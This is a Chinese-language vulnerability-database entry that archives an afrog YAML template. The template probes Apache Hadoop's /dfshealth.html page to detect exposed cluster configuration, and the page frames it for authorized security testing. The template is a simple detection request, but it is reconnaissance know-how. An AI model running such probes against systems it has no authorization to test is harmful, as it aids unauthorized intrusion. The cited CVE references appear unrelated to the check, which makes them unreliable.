---
title: 'hadoop-disclosure: Apache Hadoop Disclosure'
cve: ''
severity: 低危
type: ''
vendor: apache
product: Apache Hadoop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/hadoop-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/ESlMD3UUnnZ_czEtAX2eoS_mu9yg7cadJ-xv3cztR5yF7hJ8aTO2ycJxxBeFVQtQA0wYY1X7fDE
references:
- https://issues.apache.org/jira/browse/HADOOP-19031
- https://github.com/advisories/GHSA-f5fw-25gw-5m92
- https://www.sentinelone.com/vulnerability-database/cve-2024-23454/
- https://hadoop.apache.org/cve_list.html
- https://mondoo.com/vulnerability-intelligence/vulnerability/CVE-2024-23454
- https://www.openwall.com/lists/oss-security/2024/09/25/1
- https://advisories.gitlab.com/pkg/maven/org.apache.hadoop/hadoop-common/CVE-2024-23454/
- https://security.netapp.com/advisory/ntap-20241101-0002/
---

# hadoop-disclosure: Apache Hadoop Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ESlMD3UUnnZ_czEtAX2eoS_mu9yg7cadJ-xv3cztR5yF7hJ8aTO2ycJxxBeFVQtQA0wYY1X7fDE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Apache Hadoop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Hadoop 存在目录浏览漏洞，攻击者可以通过访问/dfshealth.html来获取Hadoop集群的配置信息。

## PoC

```yaml
id: hadoop-disclosure

info:
  name: Apache Hadoop Disclosure
  author: zan8in
  severity: low
  verified: true
  description: |-
    Apache Hadoop 存在目录浏览漏洞，攻击者可以通过访问/dfshealth.html来获取Hadoop集群的配置信息。
  tags: hadoop,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /dfshealth.html
    expression: response.status == 200 && response.body.bcontains(b'class="navbar-brand"') && response.body.bcontains(b'dfshealth.js')
expression: r0()
```

独立文件：[`pocs/2025/2025_hadoop-disclosure-apache-hadoop-disclosure.yaml`](../../pocs/2025/2025_hadoop-disclosure-apache-hadoop-disclosure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/hadoop-disclosure.yaml
- https://issues.apache.org/jira/browse/HADOOP-19031
- https://github.com/advisories/GHSA-f5fw-25gw-5m92
- https://www.sentinelone.com/vulnerability-database/cve-2024-23454/
- https://hadoop.apache.org/cve_list.html
- https://mondoo.com/vulnerability-intelligence/vulnerability/CVE-2024-23454
- https://www.openwall.com/lists/oss-security/2024/09/25/1
- https://advisories.gitlab.com/pkg/maven/org.apache.hadoop/hadoop-common/CVE-2024-23454/
- https://security.netapp.com/advisory/ntap-20241101-0002/
